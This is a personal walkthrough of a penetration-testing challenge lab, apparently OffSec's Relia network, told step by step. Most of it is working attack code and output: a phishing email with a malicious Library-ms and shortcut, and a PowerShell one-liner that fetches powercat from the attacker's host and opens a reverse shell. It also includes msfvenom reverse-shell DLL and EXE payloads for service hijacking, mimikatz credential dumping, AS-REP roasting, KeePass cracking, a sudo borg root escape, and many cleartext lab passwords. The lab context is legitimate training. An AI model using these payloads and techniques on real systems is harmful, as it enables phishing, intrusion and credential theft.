-Please don't send any office or executable attachments as they get filtered out for security reasons.
\ No newline at end of file
```

We get `maildmz@relia.com:DPuBT9tGCBrTbR` and `jim@relia.com`.
Let's check the maildmz and pass with netexec
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec smb 192.168.243.0/24 -u maildmz -p DPuBT9tGCBrTbR -d relia.com --continue-on-success
SMB         192.168.243.189 445    MAIL             [*] Windows Server 2022 Build 20348 x64 (name:MAIL) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         192.168.243.191 445    LOGIN            [*] Windows Server 2022 Build 20348 x64 (name:LOGIN) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         192.168.243.247 445    WEB02            [*] Windows Server 2022 Build 20348 x64 (name:WEB02) (domain:WEB02) (signing:False) (SMBv1:None)
SMB         192.168.243.250 445    WINPREP          [*] Windows 11 Build 22000 x64 (name:WINPREP) (domain:WINPREP) (signing:False) (SMBv1:None)
SMB         192.168.243.248 445    EXTERNAL         [*] Windows Server 2022 Build 20348 x64 (name:EXTERNAL) (domain:EXTERNAL) (signing:False) (SMBv1:None)
SMB         192.168.243.189 445    MAIL             [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         192.168.243.191 445    LOGIN            [+] relia.com\maildmz:DPuBT9tGCBrTbR 
SMB         192.168.243.247 445    WEB02            [-] relia.com\maildmz:DPuBT9tGCBrTbR STATUS_LOGON_FAILURE 
SMB         192.168.243.250 445    WINPREP          [-] relia.com\maildmz:DPuBT9tGCBrTbR STATUS_LOGON_FAILURE 
SMB         192.168.243.248 445    EXTERNAL         [+] relia.com\maildmz:DPuBT9tGCBrTbR (Guest)
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

### Phishing

What apparently phishing is the only way in omg zzz. Let's start the wsgidav server
```
wsgidav --host=0.0.0.0 --port=80 --auth=anonymous --root
/home/kali/offsec/challengelab/relia/webdav
```

```
powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('http://192.168.45.212:8000/powercat.ps1'); powercat -c 192.168.45.212 -p 4444 -e powershell"
```

```
sudo swaks -t jim@relia.com --from maildmz@relia.com --attach @config.Library-ms
--server 192.168.243.189 --body @body.txt --header "Subject: Staging Script" --
suppress-data -ap
```

### The attack flow (so the pieces make sense)

1. Victim gets the email, opens the attached `config.Library-ms`.
2. The Library file points Explorer at your WebDAV share (`http://KALI_IP`, **port 80**).
3. Explorer shows the `.lnk` shortcut sitting in that share.
4. Victim double-clicks the shortcut → runs your PowerShell one-liner.
5. The one-liner pulls `powercat.ps1` from your **Python server on 8000** and fires a reverse shell back to your **Netcat listener on 4444**.

So: WebDAV (80) serves the `.lnk`; Python (8000) serves `powercat.ps1`; Netcat (4444) catches the shell. Three terminals.

### Step 1 — RDP to WINPREP

```bash
xfreerdp /u:offsec /p:lab /v:192.168.243.250 /dynamic-resolution \
  /drive:share1,/home/kali/offsec/challengelab/relia
```

That `/drive:share1,...` is your **transfer mechanism** — the courseware never says this explicitly. Inside WINPREP it appears under _This PC_ as a redirected drive (`\\tsclient\share1`). Anything you drop there lands in `/home/kali/offsec/challengelab/relia` on Kali.

### Step 2 — Create `config.Library-ms`

In VS Code on WINPREP, new file → paste the XML → **confirm the `<url>` is your Kali tun0 IP**, not the courseware's example:

```
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
<name>@windows.storage.dll,-34582</name>
<version>6</version>
<isLibraryPinned>true</isLibraryPinned>
<iconReference>imageres.dll,-1003</iconReference>
<templateInfo>
<folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
</templateInfo>
<searchConnectorDescriptionList>
<searchConnectorDescription>
<isDefaultSaveLocation>true</isDefaultSaveLocation>
<isSupported>false</isSupported>
<simpleLocation>
<url>http://192.168.45.212</url>
</simpleLocation>
</searchConnectorDescription>
</searchConnectorDescriptionList>
</libraryDescription>
```

Save as `config.Library-ms` on the Desktop. **Important:** VS Code will try to append `.xml`. In the Save dialog, set _Save as type → All Files_, or it won't be a real Library file.

Then copy it to the mapped drive → it's now in `/home/kali/offsec/relia`.

### Step 3 — Create the shortcut (`.lnk`)

Right-click Desktop → **New → Shortcut**. In the location box paste the **entire** command on one line:

```
powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('http://192.168.45.212:8000/powercat.ps1'); powercat -c 192.168.45.212 -p 4444 -e powershell"
```

Click Next, name it something plausible (e.g. `config`), Finish. Copy the resulting `.lnk` to the mapped drive.

**Gap the book skips:** the `.lnk` must go into your **WebDAV directory**, not just `relia`. From your earlier session that's `/home/kali/offsec/challengelab/relia/webdav`. Make sure the file the Library points to and the file WebDAV serves live in the same place.

### Step 4 — Three servers on Kali

**Terminal 1 — WebDAV on port 80** (needs root for 80; this is the "address already in use" box from before, so make sure the old one is dead):

We already have.
```bash
sudo wsgidav --host=0.0.0.0 --port=80 --auth=anonymous \
  --root /home/kali/offsec/challengelab/relia/webdav
```

**Terminal 2 — powercat over HTTP on 8000:**

```bash
# find powercat first if you don't have it staged:
locate powercat.ps1    # often /usr/share/powercat/powercat.ps1
cp /usr/share/powercat/powercat.ps1 /home/kali/offsec/relia/
cd /home/kali/offsec/relia
python3 -m http.server 8000
```

(If `locate` finds nothing: `sudo apt install powercat`, or `git clone https://github.com/besimorhino/powercat`.)

**Terminal 3 — Netcat listener on 4444:**

```bash
penelope -p 4444
```

### Step 5 — Send the email

Put the pretext in `/home/kali/offsec/challengelab/relia/body.txt`, then:
```
Hey!
I checked WEBSRV1 and discovered that the previously used staging script still
exists in the Git logs. I'll remove it for security reasons.
On an unrelated note, please install the new security features on your
workstation. For this, download the attached file, double-click on it, and
execute the configuration shortcut within. Thanks!
John
```
, then:
```
sudo swaks -t jim@relia.com --from maildmz@relia.com \
  --attach @config.Library-ms \
  --server 192.168.243.189 \
  --body @body.txt \
  --header "Subject: Staging Script" \
  --suppress-data -ap
  [sudo] password for kali: 
Username: maildmz
Password: DPuBT9tGCBrTbR
=== Trying 192.168.243.189:25...
=== Connected to 192.168.243.189.
<-  220 MAIL ESMTP
 -> EHLO kali
<-  250-MAIL
<-  250-SIZE 20480000
<-  250-AUTH LOGIN
<-  250 HELP
 -> AUTH LOGIN
<-  334 VXNlcm5hbWU6
 -> bWFpbGRteg==
<-  334 UGFzc3dvcmQ6
 -> RFB1QlQ5dEdDQnJUYlI=
<-  235 authenticated.
 -> MAIL FROM:<maildmz@relia.com>
<-  250 OK
 -> RCPT TO:<jim@relia.com>
<-  250 OK
 -> DATA
<-  354 OK, send.
 -> 44 lines sent
<-  250 Queued (10.876 seconds)
 -> QUIT
<-  221 goodbye
=== Connection closed with remote host.
```

Reverse shell caught on port 4444. `netstat -ano` to show that we are in .14. I thought we were doing .189...
We logged in as jim.
 ==🟢`11th flag:local.txt`==  ==🟢`12th flag:proof.txt`==. Perform windows search. Eula.txt is nothing.
```
PS C:\Users\offsec> Get-ChildItem -Path C:\Users -Include *.txt,*.pdf,*.xls,*.xlsx,*.doc,*.docx,*.log,*.kdbx* -File -Recurse -ErrorAction SilentlyContinue

    Directory: C:\Users\jim\Desktop
Mode                 LastWriteTime         Length Name                             
-a----        11/28/2026   4:02 AM             70 local.txt  
                      
    Directory: C:\Users\jim\Documents


Mode                 LastWriteTime         Length Name                             
-a----        10/27/2022   1:57 AM           1998 Database.kdbx                                                    

    Directory: C:\Users\offsec\Desktop


Mode                 LastWriteTime         Length Name                             
-a----        11/28/2026   4:02 AM             70 proof.txt                                                            

    Directory: C:\Users\offsec\Documents

Mode                 LastWriteTime         Length Name                                                                                         
-a----          5/5/2019  11:00 AM           7490 Eula.txt                        
```

## .191
We transfer the keepass database file back to our kali.
```
## On kali
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ impacket-smbserver share $(pwd) -smb2support
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

## On Windows .14
copy Database.kdbx \\192.168.45.212\share\
```

LOL accidentally replace my first `Database.kdbx` from .248. RIP.
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ keepass2john Database.kdbx > Database.txt     
                    
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt Database.txt     
Using default input encoding: UTF-8
Loaded 1 password hash (KeePass [SHA256 AES 32/64])
Cost 1 (iteration count) is 60 for all loaded hashes
Cost 2 (version) is 2 for all loaded hashes
Cost 3 (algorithm [0=AES 1=TwoFish 2=ChaCha]) is 0 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
mercedes1        (Database)     
```

Password: mercedes1
On KeePassXC, we get these credentials.
`dmzadmin:SlimGodhoodMope`, `jim:Castello1!`

Now let's use netexec to check passwords for both the users
jim is a member on .191 and .189. dmzadmin has a pwned.
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec smb 192.168.243.0/24 -u jim -p 'Castello1!' -d relia.com --continue-on-success
SMB         192.168.243.189 445    MAIL             [*] Windows Server 2022 Build 20348 x64 (name:MAIL) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         192.168.243.191 445    LOGIN            [*] Windows Server 2022 Build 20348 x64 (name:LOGIN) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         192.168.243.248 445    EXTERNAL         [*] Windows Server 2022 Build 20348 x64 (name:EXTERNAL) (domain:EXTERNAL) (signing:False) (SMBv1:None)
SMB         192.168.243.250 445    WINPREP          [*] Windows 11 Build 22000 x64 (name:WINPREP) (domain:WINPREP) (signing:False) (SMBv1:None)
SMB         192.168.243.247 445    WEB02            [*] Windows Server 2022 Build 20348 x64 (name:WEB02) (domain:WEB02) (signing:False) (SMBv1:None)
SMB         192.168.243.189 445    MAIL             [+] relia.com\jim:Castello1! 
SMB         192.168.243.191 445    LOGIN            [+] relia.com\jim:Castello1! 
SMB         192.168.243.248 445    EXTERNAL         [+] relia.com\jim:Castello1! (Guest)
SMB         192.168.243.250 445    WINPREP          [-] relia.com\jim:Castello1! STATUS_LOGON_FAILURE 
SMB         192.168.243.247 445    WEB02            [-] relia.com\jim:Castello1! STATUS_LOGON_FAILURE 
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec winrm 192.168.243.0/24 -u jim -p 'Castello1!' -d relia.com --continue-on-success
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec rdp 192.168.243.191 -u jim -p 'Castello1!' -d relia.com --continue-on-success
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec smb 192.168.243.189 192.168.243.191 -u dmzadmin -p 'SlimGodhoodMope' -d relia.com --continue-on-success
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec winrm 192.168.243.189 192.168.243.191 -u dmzadmin -p 'SlimGodhoodMope' -d relia.com --continue-on-success
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec rdp 192.168.243.189 192.168.243.191 -u dmzadmin -p 'SlimGodhoodMope' -d relia.com --continue-on-success
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec rdp 192.168.243.191 -u dmzadmin -p 'SlimGodhoodMope' --local-auth
RDP         192.168.243.191 3389   LOGIN            [*] Windows 10 or Windows Server 2016 Build 20348 (name:LOGIN) (domain:LOGIN) (nla:True)
RDP         192.168.243.191 3389   LOGIN            [+] LOGIN\dmzadmin:SlimGodhoodMope (Pwn3d!)
```

Netexec rdp reveal pwned, we can try the login. ==🟢`13th flag:proof.txt`==
```
xfreerdp /u:dmzadmin /p:'SlimGodhoodMope' /v:192.168.243.191 /dynamic-resolution /drive:share1,/home/kali/offsec/challengelab/relia /cert:ignore
```

Time to ligolo from .14
```
# On kali
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert

# On windows target machine
certutil -urlcache -split -f http://192.168.45.212:8000/agent.exe
./agent.exe -connect 192.168.45.212:11601 -ignore-cert
```

```
# On kali ligolo-ng
session
start

## New kali session 
sudo ip route add 172.16.243.0/24 dev ligolo
```

Spray jim credentials.
```
netexec smb 172.16.243.0/24 -u jim -p 'Castello1!' --continue-on-success
SMB         172.16.243.5    445    MAIL             [*] Windows Server 2022 Build 20348 x64 (name:MAIL) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.6    445    DC02             [*] Windows Server 2022 Build 20348 x64 (name:DC02) (domain:relia.com) (signing:True) (SMBv1:None)
SMB         172.16.243.7    445    INTRANET         [*] Windows Server 2022 Build 20348 x64 (name:INTRANET) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.21   445    FILES            [*] Windows Server 2022 Build 20348 x64 (name:FILES) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.15   445    WK02             [*] Windows 11 Build 22000 x64 (name:WK02) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.30   445    WEBBY            [*] Windows Server 2022 Build 20348 x64 (name:WEBBY) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.14   445    WK01             [*] Windows 11 Build 22000 x64 (name:WK01) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.5    445    MAIL             [+] relia.com\jim:Castello1! 
SMB         172.16.243.254  445    LOGIN            [*] Windows Server 2022 Build 20348 x64 (name:LOGIN) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.6    445    DC02             [+] relia.com\jim:Castello1! 
SMB         172.16.243.7    445    INTRANET         [+] relia.com\jim:Castello1! 
SMB         172.16.243.21   445    FILES            [+] relia.com\jim:Castello1! 
SMB         172.16.243.15   445    WK02             [+] relia.com\jim:Castello1! 
SMB         172.16.243.30   445    WEBBY            [+] relia.com\jim:Castello1! 
SMB         172.16.243.14   445    WK01             [+] relia.com\jim:Castello1! 
SMB         172.16.243.254  445    LOGIN            [+] relia.com\jim:Castello1! 
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

jim has access on so many machines let's start with DC01 i.e .6
nmap scan shows us that it has port 88 kerberos open. Let's first try AS-REP Roasting.
```
impacket-GetNPUsers -dc-ip 172.16.243.6 -request -outputfile hashes.asreproast
relia.com/jim
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Password:Castello1!
Name      MemberOf                                 PasswordLastSet             LastLogon                   UAC      
michelle  CN=INTRANETRDP,CN=Users,DC=relia,DC=com  2022-10-27 05:07:31.426158  2022-10-27 09:49:41.581981  0x410200 

$krb5asrep$23$michelle@RELIA.COM:62fa884e32a7ffb211af57f8b0be0abf$9813d954b14fc96b81ff51ae765d2e7395d8efa924cf56a56784d76ec8e5464c2b9fac9f2b6bc5dea38674af2937622b393551f56e68ee070a011d7daddaa9b2943632864483a44b582a4bd8c05f34c0f1d40dcd03368619612ff0dc7415890d544e0711cb4656bba6cd8129bd596eda3640be45b75ceca37a85d58652dd18d2ea11731f53ec90c06c26afaa564becee20fc3d43178582d849210810c49d716b8aa654b26d244576f414fa3065a181f071c480f25f64608bbc62d15cba7c545060c1615937c9e2bcba7b97926519cc4f45c4dfafbf340e01f7ba3f9b80ea620c3541d662faaf

┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt michelle.hash 
Using default input encoding: UTF-8
Loaded 1 password hash (krb5asrep, Kerberos 5 AS-REP etype 17/18/23 [MD4 HMAC-MD5 RC4 / PBKDF2 HMAC-SHA1 AES 256/256 AVX2 8x])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
NotMyPassword0k? ($krb5asrep$23$michelle@RELIA.COM)     
```

`michelle:NotMyPassword0k?`
### Note:
We tried using netexec but failed.
```
netexec ldap 172.16.243.6 -u jim -p 'Castello1!' --asreproast asrep.hash 
```
Something is resolving `relia.com` to 192.168.243.189 — almost certainly a **stale `/etc/hosts` entry** (remember we added `relia.com` mappings earlier — that one's now pointing Kerberos at MAIL), or DNS from the domain handing back that address.

- Fix A — force the KDC explicitly (quickest)
Tell nxc exactly which box to do Kerberos against with `--kdcHost`:
```
netexec ldap 172.16.243.6 -u jim -p 'Castello1!' --asreproast asrep.hash --kdcHost 172.16.243.6
```
- Fix B — clean up /etc/hosts
Either way, fix the root cause so it doesn't bite you on Kerberoasting / secretsdump / everything-Kerberos later. Point the domain names at the reachable DC and kill the stale MAIL line:

## .7
Spray michelle credentials.
```
netexec rdp 172.16.243.0/24 -u michelle -p 'NotMyPassword0k?' --continue-on-success
RDP         172.16.243.15   3389   WK02             [*] Windows 10 or Windows Server 2016 Build 22000 (name:WK02) (domain:relia.com) (nla:True)
RDP         172.16.243.7    3389   INTRANET         [*] Windows 10 or Windows Server 2016 Build 20348 (name:INTRANET) (domain:relia.com) (nla:False)
RDP         172.16.243.6    3389   DC02             [*] Windows 10 or Windows Server 2016 Build 20348 (name:DC02) (domain:relia.com) (nla:True)
RDP         172.16.243.14   3389   WK01             [*] Windows 10 or Windows Server 2016 Build 22000 (name:WK01) (domain:relia.com) (nla:True)
RDP         172.16.243.30   3389   WEBBY            [*] Windows 10 or Windows Server 2016 Build 20348 (name:WEBBY) (domain:relia.com) (nla:True)
RDP         172.16.243.15   3389   WK02             [+] relia.com\michelle:NotMyPassword0k? 
RDP         172.16.243.254  3389   LOGIN            [*] Windows 10 or Windows Server 2016 Build 20348 (name:LOGIN) (domain:relia.com) (nla:True)
RDP         172.16.243.7    3389   INTRANET         [+] relia.com\michelle:NotMyPassword0k? (Pwn3d!)
RDP         172.16.243.6    3389   DC02             [+] relia.com\michelle:NotMyPassword0k? 
RDP         172.16.243.14   3389   WK01             [+] relia.com\michelle:NotMyPassword0k? 
RDP         172.16.243.30   3389   WEBBY            [+] relia.com\michelle:NotMyPassword0k? 
RDP         172.16.243.254  3389   LOGIN            [+] relia.com\michelle:NotMyPassword0k? 
```

xfreerdp into michelle. we now know that Intranet(.7) is a domain joined machine 
==🟢`14th flag:local.txt`==
```
PS C:\Users\michelle> whoami
relia\michelle
```

We find a scheduler folder at homepage. We checked permissions and it is running as nt authority.
```
PS C:\> ls
    Directory: C:\
Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----          5/8/2021   1:20 AM                PerfLogs
d-r---        10/17/2025  12:19 PM                Program Files
d-----          5/8/2021   2:39 AM                Program Files (x86)
d-----         12/9/2022   5:53 AM                Scheduler
d-r---        11/28/2026   4:00 AM                Users
d-----        10/18/2022   6:43 AM                Windows
d-----        10/18/2022   6:36 AM                xampp
-a----        10/18/2022   6:34 AM            543 .htaccess
-a----        11/28/2026   4:00 AM           6280 output.txt
-a----        10/18/2022   1:15 PM         171008 programlist.exe

PS C:\Scheduler> icacls .\scheduler.exe
.\scheduler.exe NT AUTHORITY\SYSTEM:(I)(F)
                BUILTIN\Administrators:(I)(F)
                BUILTIN\Users:(I)(RX)

Successfully processed 1 files; Failed processing 0 files
```

Need to check scheduler.exe with procmon at winprep rdp session because we need:
**Admin rights** — Procmon loads a kernel driver to capture events, so your RDP session on .7 has to be elevated/admin. If you RDP'd in as a low-priv user, it won't run.

Cook a reverse.dll file with msfvenom
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.212 LPORT=5555 -f dll -o reverse.dll
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of dll file: 9216 bytes
Saved as: reverse.dll

┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ python -m http.server 8001                                                                     
Serving HTTP on 0.0.0.0 port 8001 (http://0.0.0.0:8001/) ...
```

```
certutil -urlcache -f http://192.168.45.212:8001/reverse.dll beyondhelper.dll
```

Now let's restart the service. Starting our penelope listener on port 5555.
```
Restart-Service scheduler
```

Caught shell on port 5555. ==🟢`15th flag:proof.txt`==
Transfer mimikatz.exe 
```
certutil -urlcache -f http://192.168.45.212:8001/mimikatz.exe mimikatz.exe
```

```
mimikatz.exe
mimikatz # privilege::debug
mimikatz # sekurlsa::logonPasswords
...
Authentication Id : 0 ; 110700 (00000000:0001b06c)
Session           : Service from 0
User Name         : andrea
Domain            : RELIA
Logon Server      : DC02
Logon Time        : 11/28/2026 4:00:03 AM
SID               : S-1-5-21-3972710054-930304531-4277621697-1106
        msv :
         [00000003] Primary
         * Username : andrea
         * Domain   : RELIA
         * NTLM     : ce3f12443651168b3793f5fbcccff9db
         * SHA1     : 65b6774d091b82d025fc5422368f9d3d34589b84
         * DPAPI    : 6739979a37698ce72d0401422d3203c2
        tspkg :
        wdigest :
         * Username : andrea
         * Domain   : RELIA
         * Password : (null)
        kerberos :
         * Username : andrea
         * Domain   : RELIA.COM
         * Password : PasswordPassword_6
        ssp :
        credman :
        cloudap :
...
mimikatz # lsadump::sam
```

We got `andrea:PasswordPassword_6` credential.

## .15

### Outdated

> [!warning] Outdated as of 2026-11-29
> Guide said michelle could read the `scripts` share directly.
> In my instance she couldn't — had to get there via <what actually worked>.


We still have yet to enumerate michelle on smb on the machines
```
netexec smb 172.16.243.0/24 -u michelle -p 'NotMyPassword0k?' --continue-on-success
SMB         172.16.243.6    445    DC02             [*] Windows Server 2022 Build 20348 x64 (name:DC02) (domain:relia.com) (signing:True) (SMBv1:None)
SMB         172.16.243.7    445    INTRANET         [*] Windows Server 2022 Build 20348 x64 (name:INTRANET) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.30   445    WEBBY            [*] Windows Server 2022 Build 20348 x64 (name:WEBBY) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.21   445    FILES            [*] Windows Server 2022 Build 20348 x64 (name:FILES) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.14   445    WK01             [*] Windows 11 Build 22000 x64 (name:WK01) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.15   445    WK02             [*] Windows 11 Build 22000 x64 (name:WK02) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.5    445    MAIL             [*] Windows Server 2022 Build 20348 x64 (name:MAIL) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.254  445    LOGIN            [*] Windows Server 2022 Build 20348 x64 (name:LOGIN) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         172.16.243.6    445    DC02             [+] relia.com\michelle:NotMyPassword0k? 
SMB         172.16.243.7    445    INTRANET         [+] relia.com\michelle:NotMyPassword0k? 
SMB         172.16.243.30   445    WEBBY            [+] relia.com\michelle:NotMyPassword0k? 
SMB         172.16.243.21   445    FILES            [+] relia.com\michelle:NotMyPassword0k? 
SMB         172.16.243.14   445    WK01             [+] relia.com\michelle:NotMyPassword0k? 
SMB         172.16.243.15   445    WK02             [+] relia.com\michelle:NotMyPassword0k? 
SMB         172.16.243.5    445    MAIL             [+] relia.com\michelle:NotMyPassword0k? 
SMB         172.16.243.254  445    LOGIN            [+] relia.com\michelle:NotMyPassword0k? 
```

so we have smb open on many machines let's start with .21
```
impacket-smbclient relia.com/michelle:"NotMyPassword0k?"@172.16.243.21

prompt off 
recurse on 
mget *
```

### Patched
```
netexec rdp 172.16.243.0/24 -u andrea -p 'PasswordPassword_6' --continue-on-success
RDP         172.16.243.6    3389   DC02             [*] Windows 10 or Windows Server 2016 Build 20348 (name:DC02) (domain:relia.com) (nla:True)
RDP         172.16.243.14   3389   WK01             [*] Windows 10 or Windows Server 2016 Build 22000 (name:WK01) (domain:relia.com) (nla:True)
RDP         172.16.243.15   3389   WK02             [*] Windows 10 or Windows Server 2016 Build 22000 (name:WK02) (domain:relia.com) (nla:True)
RDP         172.16.243.30   3389   WEBBY            [*] Windows 10 or Windows Server 2016 Build 20348 (name:WEBBY) (domain:relia.com) (nla:True)
RDP         172.16.243.7    3389   INTRANET         [*] Windows 10 or Windows Server 2016 Build 20348 (name:INTRANET) (domain:relia.com) (nla:False)
RDP         172.16.243.6    3389   DC02             [+] relia.com\andrea:PasswordPassword_6 
RDP         172.16.243.254  3389   LOGIN            [*] Windows 10 or Windows Server 2016 Build 20348 (name:LOGIN) (domain:relia.com) (nla:True)
RDP         172.16.243.14   3389   WK01             [+] relia.com\andrea:PasswordPassword_6 
RDP         172.16.243.15   3389   WK02             [+] relia.com\andrea:PasswordPassword_6 (Pwn3d!)
RDP         172.16.243.30   3389   WEBBY            [+] relia.com\andrea:PasswordPassword_6 
RDP         172.16.243.7    3389   INTRANET         [+] relia.com\andrea:PasswordPassword_6 
RDP         172.16.243.254  3389   LOGIN            [+] relia.com\andrea:PasswordPassword_6 
```

xfreerdp login as andrea. ==🟢`16th flag:local.txt`==
In `C:/` we see a suspicious scheduler.ps1 
```
try {
    & C:\updatecollector\updatecollctor.exe

} catch {

    Write-Output "[-] Updates couldn't be collected!"
    Write-Output "[!] Update cache will be used"
}
copy C:\Users\milana\beyondupdater.exe C:\updater\beyondupdater.exe
Start-Sleep -Seconds 5
& "C:\updater\beyondupdater.exe"
Start-Sleep -Seconds 5
del C:\updater\beyondupdater.exe
```

```
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.212 LPORT=6666 -f exe -o updatecollctor.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: updatecollctor.exe


certutil -urlcache -f http://192.168.45.212:8001/updatecollctor.exe updatecollctor.exe
```

Caught shell as milana at port 6666. ==🟢`17th flag:proof.txt`==
```
## On kali
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ impacket-smbserver share $(pwd) -smb2support
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

## On Windows .14
copy Database.kdbx \\192.168.45.212\share\Database2.kdbx
```

Obtained `sarah:placeholder` and her ssh key from KeePassXC
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ keepass2john Database2.kdbx > Database2.txt

┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt Database2.txt
Using default input encoding: UTF-8
Loaded 1 password hash (KeePass [SHA256 AES 32/64])
Cost 1 (iteration count) is 60 for all loaded hashes
Cost 2 (version) is 2 for all loaded hashes
Cost 3 (algorithm [0=AES 1=TwoFish 2=ChaCha]) is 0 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
destiny1         (Database2)     
```

## .19
Spray sarah ssh key with netexec
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia/relia2]
└─$ netexec ssh 172.16.243.0/24 -u sarah --key-file sarah_id_rsa -p ''
SSH         172.16.243.19   22     172.16.243.19    [*] SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5
SSH         172.16.243.19   22     172.16.243.19    [+] sarah: (keyfile: sarah_id_rsa)  Linux - Shell access!
SSH         172.16.243.20   22     172.16.243.20    [*] SSH-2.0-OpenSSH_7.9 FreeBSD-20200214
SSH         172.16.243.20   22     172.16.243.20    [-] sarah:
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

SSH in. ==🟢`18th flag:local.txt`==
```
╔══════════╣ Checking 'sudo -l', sudoers files, and privileged Python paths (T1548.003)
╚ https://book.hacktricks.wiki/en/linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-and-suid                                          
Matching Defaults entries for sarah on lab-pwk2-student-cl2-19-ubuntu20-backup-243-193:                                                                     
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User sarah may run the following commands on lab-pwk2-student-cl2-19-ubuntu20-backup-243-193:
    (ALL) NOPASSWD: /usr/bin/borg list *
    (ALL) NOPASSWD: /usr/bin/borg extract *
    (ALL) NOPASSWD: /usr/bin/borg mount *
Matching Defaults entries for sarah on lab-pwk2-student-cl2-19-ubuntu20-backup-243-193:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User sarah may run the following commands on lab-pwk2-student-cl2-19-ubuntu20-backup-243-193:
    (ALL) NOPASSWD: /usr/bin/borg list *
    (ALL) NOPASSWD: /usr/bin/borg extract *
    (ALL) NOPASSWD: /usr/bin/borg mount *
Sudo secure_path candidate 1 entry 5 has symlink component /sbin; target access is ambiguous
Sudo secure_path candidate 1 entry 6 has symlink component /bin; target access is ambiguous

```

Run GTFObins command to obtain root. ==🟢`19th flag:proof.txt`==
```
sarah@lab-pwk2-student-cl2-19-ubuntu20-backup-243-193:/tmp$ sudo borg extract @:/::: --rsh "/bin/sh -c '/bin/sh </dev/tty >/dev/tty 2>/dev/tty'"            
# whoami                                                                                                                                                    
root                 
```

Look around for abit
```
cat createbackup.sh 
#!/bin/bash                                                                                                                                                 

# Trim the USB backups so we only have the past 20 or so.                                                                                                   
USB_BACKUPS=`BORG_PASSPHRASE="xinyVzoH2AnJpRK9sfMgBA" borg list --json /opt/borgbackup/ | jq '.archives | sort_by(.time) | reverse[] | select(.name | startswith("usb"))' | jq -s`                                                       ...

cat config.json
{
    "user": "amy",
    "pass": "0814b6b7f0de51ecf54ca5b6e6e612bf"
}    

cat rsync.sh
